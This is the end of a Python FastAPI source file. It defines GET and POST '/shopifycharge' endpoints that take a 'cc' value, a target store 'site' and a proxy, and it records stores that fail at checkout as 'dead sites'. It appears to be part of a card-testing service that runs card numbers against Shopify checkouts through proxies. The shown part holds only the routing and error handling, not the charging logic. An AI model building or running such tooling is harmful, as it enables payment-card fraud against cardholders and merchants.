        "PROPOSAL1_ERR", "PROPOSAL2_ERR", "SUBMIT_ERR",
        "NO_RECEIPT", "RATE_LIMITED",
    )):
        mark_dead_site(domain)

    result["dev"]         = DEV
    result["dev_channel"] = DEV_CHANNEL
    return JSONResponse(result)


@app.get("/shopifycharge")
async def charge_get(cc: str, site: str | None = None, proxy: str | None = None):
    return await _charge(cc, site=site, proxy=proxy)


@app.post("/shopifycharge")
async def charge_post(req: ChargeReq):
    return await _charge(req.cc, site=req.site, proxy=req.proxy)


if __name__ == "__main__":
    uvicorn.run(app, host="0.0.0.0", port=API_PORT, log_level="warning")
